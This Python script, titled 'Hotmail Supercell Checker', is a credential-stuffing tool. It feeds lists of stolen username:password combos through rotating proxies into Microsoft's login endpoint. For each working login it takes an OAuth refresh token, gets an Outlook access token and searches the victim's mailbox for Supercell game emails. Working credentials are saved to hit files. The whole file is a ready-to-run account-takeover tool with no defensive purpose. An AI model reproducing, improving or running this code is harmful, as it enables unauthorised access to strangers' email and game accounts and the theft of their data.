#!/usr/bin/env python3
# Hotmail Supercell Checker by MOHIT_PLAYZ

import requests
import json
import random
import threading
import time
import os
import sys
import re
import urllib.parse
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from colorama import init, Fore, Style
import urllib3

# Suppress SSL warnings
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Initialize colorama
init(autoreset=True)

class HotmailSupercellChecker:
    def __init__(self):
        self.hits = 0
        self.bad = 0
        self.custom = 0
        self.twofactor = 0
        self.retries = 0
        self.total = 0
        self.lock = threading.Lock()
        self.session = requests.Session()
        self.session.verify = False
        
        # Banner
        print(f"""
{Fore.CYAN}╔══════════════════════════════════════════════════════════╗
║                                                              ║
║     ██╗  ██╗ ██████╗ ████████╗███╗   ███╗ █████╗ ██╗██╗     ║
║     ██║  ██║██╔═══██╗╚══██╔══╝████╗ ████║██╔══██╗██║██║     ║
║     ███████║██║   ██║   ██║   ██╔████╔██║███████║██║██║     ║
║     ██╔══██║██║   ██║   ██║   ██║╚██╔╝██║██╔══██║██║██║     ║
║     ██║  ██║╚██████╔╝   ██║   ██║ ╚═╝ ██║██║  ██║██║███████╗║
║     ╚═╝  ╚═╝ ╚═════╝    ╚═╝   ╚═╝     ╚═╝╚═╝  ╚═╝╚═╝╚══════╝║
║                                                              ║
║ Hotmail Supercell Checker by killarua    ║                          
║                                   ║
║                                       ║
║                                                              ║
╚══════════════════════════════════════════════════════════╝{Style.RESET_ALL}
        """)
    
    def load_combo(self, combo_file):
        """Load combo file"""
        if not os.path.exists(combo_file):
            print(f"{Fore.RED}[!] Combo file not found: {combo_file}{Style.RESET_ALL}")
            return []
        
        combos = []
        with open(combo_file, 'r', encoding='utf-8', errors='ignore') as f:
            for line in f:
                line = line.strip()
                if ':' in line:
                    combos.append(line)
        
        return combos
    
    def load_proxies(self, proxy_file):
        """Load proxy file"""
        if not os.path.exists(proxy_file):
            print(f"{Fore.YELLOW}[!] Proxy file not found. Using direct connection.{Style.RESET_ALL}")
            return []
        
        proxies = []
        with open(proxy_file, 'r', encoding='utf-8', errors='ignore') as f:
            for line in f:
                line = line.strip()
                if line and not line.startswith('#'):
                    if '://' not in line:
                        line = f'http://{line}'
                    proxies.append(line)
        
        return proxies
    
    def get_proxy(self, proxy_list, proxy_usage_count):
        """Get a random proxy with usage tracking"""
        if not proxy_list:
            return None
        
        available_proxies = [p for p in proxy_list if proxy_usage_count.get(p, 0) < 8]
        
        if not available_proxies:
            proxy_usage_count.clear()
            available_proxies = proxy_list
        
        proxy = random.choice(available_proxies)
        proxy_usage_count[proxy] = proxy_usage_count.get(proxy, 0) + 1
        
        return {
            'http': proxy,
            'https': proxy
        }
    
    def check_account(self, username, password, proxy_list=None, proxy_usage_count=None):
        """Check a single account"""
        try:
            # Step 1: Microsoft Login
            login_url = "https://login.live.com/ppsecure/post.srf?client_id=0000000048170EF2&redirect_uri=https%3A%2F%2Flogin.live.com%2Foauth20_desktop.srf&response_type=token&scope=service%3A%3Aoutlook.office.com%3A%3AMBI_SSL&display=touch&username={username}&contextid=2CCDB02DC526CA71&bk=1665024852&uaid=a5b22c26bc704002ac309462e8d061bb&pid=15216"
            
            # Prepare login payload
            payload = {
                'ps': '2',
                'psRNGCDefaultType': '',
                'psRNGCEntropy': '',
                'psRNGCSLK': '',
                'canary': '',
                'ctx': '',
                'hpgrequestid': '',
                'PPFT': '-Div0Bt28gmyaHIfgDZtd5xvxnb7eeDAQOIjXkqyoF1ekQB6gLEqbSdzNE05qpz*B1Q82VKHs*RNXPa8xZG1TJS5HGKjFMxGcQ51PMU77ulAR!JjAUTPM*Am5lkZU6Sa!wIdI6zYnUI8VYQHQOCJLb*lRsaiV5MhGQieznZ!EynMuuBHbBfLr28btqCBqLhzZXQ$$',
                'PPSX': 'Pa',
                'NewUser': '1',
                'FoundMSAs': '',
                'fspost': '0',
                'i21': '0',
                'CookieDisclosure': '0',
                'IsFidoSupported': '1',
                'isSignupPost': '0',
                'isRecoveryAttemptPost': '0',
                'i13': '1',
                'login': username,
                'loginfmt': username,
                'type': '11',
                'LoginOptions': '1',
                'lrt': '',
                'lrtPartition': '',
                'hisRegion': '',
                'hisScaleUnit': '',
                'passwd': password
            }
            
            headers = {
                'Origin': 'https://login.live.com',
                'Content-Type': 'application/x-www-form-urlencoded',
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36',
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
                'Sec-Fetch-Site': 'same-origin',
                'Sec-Fetch-Mode': 'navigate',
                'Sec-Fetch-User': '?1',
                'Sec-Fetch-Dest': 'document',
                'Referer': 'https://login.live.com/oauth20_authorize.srf?client_id=0000000048170EF2&redirect_uri=https%3A%2F%2Flogin.live.com%2Foauth20_desktop.srf&response_type=token&scope=service%3A%3Aoutlook.office.com%3A%3AMBI_SSL&uaid=a5b22c26bc704002ac309462e8d061bb&display=touch&username={username}',
                'Accept-Language': 'en-US,en;q=0.9',
                'Cookie': 'MSPRequ=id=N&lt=1716447264&co=1; uaid=a5b22c26bc704002ac309462e8d061bb; MSPOK=$uuid-13a3c70b-5026-45a1-84df-99ba880a29e1; OParams=11O.Dor!ityyROuDARitpqlq4!6jDuS3TVfYeLnCZLW20ulsO01Qdr0qXZuVyFO!VZa*Ode4!5h*e1lPmdhKFK*6ILTEw4ijD1A8v7hGiQ8bGpPjhK3yWl0EV*mAvY4JhtfpSjuRnVhijB9BBans*iz34S6vrrGPp33lLT587mBFUxPivMbVSru!YTfb0UOm1orslTW9OU0Swk!a!SLJBnMnMD*fzrT*NgzjbkQkWYIBGvKY5*IM5n8iVuQAaElo9KJHfzxnnEdy4RBOhlUdJTexq3ggPsaje8GeZfSN0C78uHTH4J8zXgXFtGqjM5lu!mjcBIF0Y5HqLO4okxAlSs3c0BoY7OOGYeYRpnqhZvgRgmdHSgcH8sLtn1ln2Hr8iGoiAQ$$; MicrosoftApplicationsTelemetryDeviceId=60aecd7a-f1a5-4753-b014-1f35eaee233c; ai_session=MJm/eRczdMHWqhQym5bUBG|1716447265233|1716447265233; MSFPC=GUID=8edf406d4669417a93d813d0d4a37bc1&HASH=8edf&LV=202405&V=4&LU=1716447268126',
                'Accept-Encoding': 'gzip, deflate',
                'Content-Length': '566'
            }
            
            # Use proxy if available
            proxy = None
            if proxy_list and proxy_usage_count:
                proxy = self.get_proxy(proxy_list, proxy_usage_count)
            
            # Send login request
            try:
                if proxy:
                    response = requests.post(
                        login_url,
                        data=payload,
                        headers=headers,
                        proxies=proxy,
                        timeout=30,
                        verify=False,
                        allow_redirects=False
                    )
                else:
                    response = requests.post(
                        login_url,
                        data=payload,
                        headers=headers,
                        timeout=30,
                        verify=False,
                        allow_redirects=False
                    )
            except requests.exceptions.RequestException:
                with self.lock:
                    self.retries += 1
                return "RETRY"
            
            response_text = response.text
            
            # Check for failure conditions
            if "Your account or password is incorrect." in response_text:
                with self.lock:
                    self.bad += 1
                return "BAD"
            
            if "That Microsoft account doesn't exist." in response_text:
                with self.lock:
                    self.bad += 1
                return "BAD"
            
            if "Sign in to your Microsoft account" in response_text:
                with self.lock:
                    self.bad += 1
                return "BAD"
            
            # Check for ban condition
            if ",AC:null,urlFedConvertRename" in response_text:
                with self.lock:
                    self.bad += 1
                return "BAN"
            
            # Check for 2FA
            if "account.live.com/recover?mkt" in response_text or \
               "recover?mkt" in response_text or \
               "account.live.com/identity/confirm?mkt" in response_text or \
               "Email/Confirm?mkt" in response_text:
                with self.lock:
                    self.twofactor += 1
                return "2FA"
            
            # Check for custom conditions
            if "/cancel?mkt=" in response_text or "/Abuse?mkt=" in response_text:
                with self.lock:
                    self.custom += 1
                return "CUSTOM"
            
            # Check for success
            success_cookies = 'ANON' in str(response.cookies) or 'WLSSC' in str(response.cookies)
            success_address = 'https://login.live.com/oauth20_desktop.srf?' in response.headers.get('Location', '')
            
            if success_cookies or success_address:
                # Extract cookies for next steps
                cookies = response.cookies
                
                # Get MSPCID cookie
                mspcid = cookies.get('MSPCID', '')
                
                # Parse refresh token from Location header
                location = response.headers.get('Location', '')
                refresh_token = None
                
                if 'refresh_token=' in location:
                    start = location.find('refresh_token=') + len('refresh_token=')
                    end = location.find('&', start)
                    if end == -1:
                        end = len(location)
                    refresh_token = location[start:end]
                
                if not refresh_token:
                    # Try alternative method
                    try:
                        if '#' in location:
                            fragment = location.split('#')[1]
                            params = dict(x.split('=') for x in fragment.split('&') if '=' in x)
                            refresh_token = params.get('refresh_token')
                    except:
                        pass
                
                if not refresh_token:
                    with self.lock:
                        self.bad += 1
                    return "BAD"
                
                # Step 2: Get access token using refresh token
                token_url = "https://login.live.com/oauth20_token.srf"
                
                token_payload = {
                    'grant_type': 'refresh_token',
                    'client_id': '0000000048170EF2',
                    'scope': 'https://substrate.office.com/User-Internal.ReadWrite',
                    'redirect_uri': 'https://login.live.com/oauth20_desktop.srf',
                    'refresh_token': refresh_token,
                    'uaid': 'db28da170f2a4b85a26388d0a6cdbb6e'
                }
                
                token_headers = {
                    'x-ms-sso-Ignore-SSO': '1',
                    'User-Agent': 'Outlook-Android/2.0',
                    'Content-Type': 'application/x-www-form-urlencoded',
                    'Content-Length': '547',
                    'Host': 'login.live.com',
                    'Connection': 'Keep-Alive',
                    'Accept-Encoding': 'gzip'
                }
                
                try:
                    if proxy:
                        token_response = requests.post(
                            token_url,
                            data=token_payload,
                            headers=token_headers,
                            proxies=proxy,
                            timeout=30,
                            verify=False
                        )
                    else:
                        token_response = requests.post(
                            token_url,
                            data=token_payload,
                            headers=token_headers,
                            timeout=30,
                            verify=False
                        )
                except requests.exceptions.RequestException:
                    with self.lock:
                        self.retries += 1
                    return "RETRY"
                
                if token_response.status_code != 200:
                    with self.lock:
                        self.bad += 1
                    return "BAD"
                
                try:
                    token_data = token_response.json()
                    access_token = token_data.get('access_token')
                    
                    if not access_token:
                        with self.lock:
                            self.bad += 1
                        return "BAD"
                    
                    # Step 3: Check for Supercell emails
                    outlook_headers = {
                        'User-Agent': 'Outlook-Android/2.0',
                        'Pragma': 'no-cache',
                        'Accept': 'application/json',
                        'ForceSync': 'false',
                        'Authorization': f'Bearer {access_token}',
                        'X-AnchorMailbox': f'CID:{refresh_token}',
                        'Host': 'substrate.office.com',
                        'Connection': 'Keep-Alive',
                        'Accept-Encoding': 'gzip'
                    }
                    
                    # Search for Supercell emails
                    search_url = "https://outlook.live.com/search/api/v2/query?n=124&cv=tNZ1DVP5NhDwG%2FDUCelaIu.124"
                    
                    search_payload = {
                        "Cvid": "7ef2720e-6e59-ee2b-a217-3a4f427ab0f7",
                        "Scenario": {"Name": "owa.react"},
                        "TimeZone": "Egypt Standard Time",
                        "TextDecorations": "Off",
                        "EntityRequests": [{
                            "EntityType": "Conversation",
                            "ContentSources": ["Exchange"],
                            "Filter": {
                                "Or": [
                                    {"Term": {"DistinguishedFolderName": "msgfolderroot"}},
                                    {"Term": {"DistinguishedFolderName": "DeletedItems"}}
                                ]
                            },
                            "From": 0,
                            "Query": {"QueryString": "noreply@id.supercell.com"},
                            "RefiningQueries": None,
                            "Size": 25,
                            "Sort": [
                                {"Field": "Score", "SortDirection": "Desc", "Count": 3},
                                {"Field": "Time", "SortDirection": "Desc"}
                            ],
                            "EnableTopResults": True,
                            "TopResultsCount": 3
                        }],
                        "AnswerEntityRequests": [{
                            "Query": {"QueryString": "noreply@id.supercell.com"},
                            "EntityTypes": ["Event", "File"],
                            "From": 0,
                            "Size": 10,
                            "EnableAsyncResolution": True
                        }],
                        "QueryAlterationOptions": {
                            "EnableSuggestion": True,
                            "EnableAlteration": True,
                            "SupportedRecourseDisplayTypes": [
                                "Suggestion", "NoResultModification", 
                                "NoResultFolderRefinerModification", 
                                "NoRequeryModification", "Modification"
                            ]
                        },
                        "LogicalId": "446c567a-02d9-b739-b9ca-616e0d45905c"
                    }
                    
                    try:
                        if proxy:
                            search_response = requests.post(
                                search_url,
                                json=search_payload,
                                headers=outlook_headers,
                                proxies=proxy,
                                timeout=30,
                                verify=False
                            )
                        else:
                            search_response = requests.post(
                                search_url,
                                json=search_payload,
                                headers=outlook_headers,
                                timeout=30,
                                verify=False
                            )
                    except requests.exceptions.RequestException:
                        with self.lock:
                            self.retries += 1
                        return "RETRY"
                    
                    if search_response.status_code != 200:
                        with self.lock:
                            self.custom += 1
                        self.save_result(username, password, "NOT LINKED", proxy)
                        return "CUSTOM"
                    
                    try:
                        search_data = search_response.json()
                        
                        # Extract total messages
                        total_msgs = 0
                        
                        # Try to find Total in the response
                        if 'EntityRequests' in search_data and len(search_data['EntityRequests']) > 0:
                            entity_data = search_data['EntityRequests'][0]
                            if 'Total' in entity_data:
                                total_msgs = int(entity_data['Total'])
                        
                        # Alternative extraction method
                        search_text = json.dumps(search_data)
                        if '"Total":' in search_text:
                            try:
                                start = search_text.find('"Total":') + len('"Total":')
                                end = search_text.find(',', start)
                                total_str = search_text[start:end].strip()
                                total_msgs = int(total_str)
                            except:
                                pass
                        
                        # Check if linked to Supercell
                        if total_msgs <= 0:
                            hit_type = "NOT LINKED"
                            hit_info = "No Supercell emails found"
                            with self.lock:
                                self.custom += 1
                        else:
                            hit_type = "SUPERCELL LINKED"
                            hit_info = f"Found {total_msgs} Supercell emails"
                            with self.lock:
                                self.hits += 1
                        
                        # Save the result
                        self.save_result(username, password, hit_info, proxy, hit_type)
                        return "HIT" if total_msgs > 0 else "CUSTOM"
                        
                    except json.JSONDecodeError:
                        with self.lock:
                            self.custom += 1
                        self.save_result(username, password, "ERROR PARSING", proxy)
                        return "CUSTOM"
                    
                except json.JSONDecodeError:
                    with self.lock:
                        self.bad += 1
                    return "BAD"
            else:
                with self.lock:
                    self.bad += 1
                return "BAD"
                
        except Exception as e:
            with self.lock:
                self.retries += 1
            return "RETRY"
    
    def save_result(self, username, password, info, proxy=None, hit_type="CUSTOM"):
        """Save result to appropriate file"""
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        proxy_info = proxy['http'] if proxy else "DIRECT"
        
        result_line = f"[{timestamp}][{proxy_info}] {username}:{password} - [{info}]\n"
        
        # Save to appropriate file based on hit type
        if hit_type == "SUPERCELL LINKED":
            with open("supercell_linked.txt", "a", encoding="utf-8") as f:
                f.write(f"{username}:{password} | {info}\n")
            
            with open("all_hits.txt", "a", encoding="utf-8") as f:
                f.write(result_line)
                
        elif hit_type == "NOT LINKED":
            with open("not_linked.txt", "a", encoding="utf-8") as f:
                f.write(f"{username}:{password} | {info}\n")
                
        elif hit_type == "2FA":
            with open("twofactor.txt", "a", encoding="utf-8") as f:
                f.write(f"{username}:{password} | {info}\n")
        
        # Always save to master log
        with open("checker_log.txt", "a", encoding="utf-8") as f:
            f.write(result_line)
    
    def print_stats(self, running=True):
        """Print current statistics"""
        if running:
            sys.stdout.write(f"\r{Fore.CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━{Style.RESET_ALL}\n")
            sys.stdout.write(f"  {Fore.YELLOW}Status:{Style.RESET_ALL} {Fore.GREEN}Running{Style.RESET_ALL} | "
                           f"{Fore.YELLOW}Total:{Style.RESET_ALL} {Fore.WHITE}{self.total:,}{Style.RESET_ALL} | "
                           f"{Fore.YELLOW}Linked:{Style.RESET_ALL} {Fore.GREEN}{self.hits:,}{Style.RESET_ALL} | "
                           f"{Fore.YELLOW}2FA:{Style.RESET_ALL} {Fore.MAGENTA}{self.twofactor:,}{Style.RESET_ALL} | "
                           f"{Fore.YELLOW}Custom:{Style.RESET_ALL} {Fore.CYAN}{self.custom:,}{Style.RESET_ALL} | "
                           f"{Fore.YELLOW}Bad:{Style.RESET_ALL} {Fore.RED}{self.bad:,}{Style.RESET_ALL} | "
                           f"{Fore.YELLOW}Retries:{Style.RESET_ALL} {Fore.YELLOW}{self.retries:,}{Style.RESET_ALL}\n")
            sys.stdout.write(f"  {Fore.YELLOW}Progress:{Style.RESET_ALL} {Fore.WHITE}{(self.hits + self.bad + self.custom + self.twofactor):,}/{self.total:,}{Style.RESET_ALL} | "
                           f"{Fore.YELLOW}Success Rate:{Style.RESET_ALL} {Fore.GREEN}{(self.hits/self.total*100 if self.total > 0 else 0):.2f}%{Style.RESET_ALL}")
            sys.stdout.flush()
        else:
            print(f"\n{Fore.CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━{Style.RESET_ALL}")
            print(f"{Fore.GREEN}✅ CHECKING COMPLETE!{Style.RESET_ALL}")
            print(f"{Fore.CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━{Style.RESET_ALL}")
            print(f"{Fore.YELLOW}📊 FINAL STATISTICS:{Style.RESET_ALL}")
            print(f"  {Fore.WHITE}Total Accounts: {self.total:,}{Style.RESET_ALL}")
            print(f"  {Fore.GREEN}Supercell Linked: {self.hits:,}{Style.RESET_ALL}")
            print(f"  {Fore.MAGENTA}2FA Accounts: {self.twofactor:,}{Style.RESET_ALL}")
            print(f"  {Fore.CYAN}Not Linked/Custom: {self.custom:,}{Style.RESET_ALL}")
            print(f"  {Fore.RED}Bad/Failed: {self.bad:,}{Style.RESET_ALL}")
            print(f"  {Fore.YELLOW}Retries: {self.retries:,}{Style.RESET_ALL}")
            
            if self.total > 0:
                success_rate = (self.hits / self.total) * 100
                print(f"  {Fore.YELLOW}Success Rate: {success_rate:.2f}%{Style.RESET_ALL}")
            
            print(f"\n{Fore.GREEN}📁 Results saved to:{Style.RESET_ALL}")
            print(f"  {Fore.CYAN}supercell_linked.txt{Style.RESET_ALL} - Accounts linked to Supercell")
            print(f"  {Fore.CYAN}not_linked.txt{Style.RESET_ALL} - Accounts not linked to Supercell")
            print(f"  {Fore.CYAN}twofactor.txt{Style.RESET_ALL} - Accounts with 2FA enabled")
            print(f"  {Fore.CYAN}checker_log.txt{Style.RESET_ALL} - Complete log with timestamps")
            print(f"  {Fore.CYAN}all_hits.txt{Style.RESET_ALL} - All successful logins")
            
            print(f"{Fore.CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━{Style.RESET_ALL}")
    
    def run_checker(self, combo_file, proxy_file=None, max_workers=25):
        """Main checker function"""
        # Load combos
        combos = self.load_combo(combo_file)
        if not combos:
            print(f"{Fore.RED}[!] No combos loaded. Exiting.{Style.RESET_ALL}")
            return
        
        self.total = len(combos)
        print(f"{Fore.GREEN}[+] Loaded {self.total:,} combos{Style.RESET_ALL}")
        
        # Load proxies
        proxy_list = []
        proxy_usage_count = {}
        if proxy_file:
            proxy_list = self.load_proxies(proxy_file)
            if proxy_list:
                print(f"{Fore.GREEN}[+] Loaded {len(proxy_list):,} proxies{Style.RESET_ALL}")
            else:
                print(f"{Fore.YELLOW}[!] No proxies loaded. Using direct connection.{Style.RESET_ALL}")
        
        print(f"{Fore.GREEN}[+] Starting with {min(max_workers, self.total)} workers{Style.RESET_ALL}")
        print(f"{Fore.CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━{Style.RESET_ALL}")
        
        # Start checking
        start_time = time.time()
        
        # Process combos in batches
        batch_size = 500
        completed = 0
        
        for i in range(0, len(combos), batch_size):
            batch = combos[i:i + batch_size]
            
            with ThreadPoolExecutor(max_workers=min(max_workers, len(batch))) as executor:
                futures = []
                for combo in batch:
                    try:
                        username, password = combo.split(':', 1)
                        futures.append(
                            executor.submit(
                                self.check_account,
                                username.strip(),
                                password.strip(),
                                proxy_list,
                                proxy_usage_count
                            )
                        )
                    except:
                        continue
                
                # Process results
                for future in as_completed(futures):
                    result = future.result()
                    completed += 1
                    
                    # Print stats every 50 accounts or every 10 seconds
                    if completed % 50 == 0 or time.time() - start_time > 10:
                        self.print_stats()
                        start_time = time.time()
        
        # Final stats
        self.print_stats(running=False)
        
        # Save summary
        self.save_summary()
    
    def save_summary(self):
        """Save session summary"""
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        
        summary = f"""HOTMAIL SUPERCELL CHECKER - SESSION SUMMARY
Date: {timestamp}
Total Accounts: {self.total}
Supercell Linked: {self.hits}
2FA Accounts: {self.twofactor}
Not Linked/Custom: {self.custom}
Bad/Failed: {self.bad}
Retries: {self.retries}
Success Rate: {(self.hits/self.total*100 if self.total > 0 else 0):.2f}%
"""
        
        with open("checker_summary.txt", "w", encoding="utf-8") as f:
            f.write(summary)
        
        print(f"{Fore.GREEN}[+] Session summary saved to checker_summary.txt{Style.RESET_ALL}")

def main():
    checker = HotmailSupercellChecker()
    
    print(f"{Fore.YELLOW}[?] Enter combo file path:{Style.RESET_ALL}")
    combo_file = input("> ").strip()
    
    print(f"{Fore.YELLOW}[?] Enter proxy file path (press Enter for no proxies):{Style.RESET_ALL}")
    proxy_file = input("> ").strip()
    if not proxy_file:
        proxy_file = None
    
    print(f"{Fore.YELLOW}[?] Max workers (default 25):{Style.RESET_ALL}")
    max_workers_input = input("> ").strip()
    try:
        max_workers = int(max_workers_input) if max_workers_input else 25
    except:
        max_workers = 25
    
    print(f"{Fore.CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━{Style.RESET_ALL}")
    
    try:
        checker.run_checker(combo_file, proxy_file, max_workers)
    except KeyboardInterrupt:
        print(f"\n{Fore.RED}[!] Checker interrupted by user.{Style.RESET_ALL}")
    except Exception as e:
        print(f"{Fore.RED}[!] Error: {e}{Style.RESET_ALL}")

if __name__ == "__main__":
    main()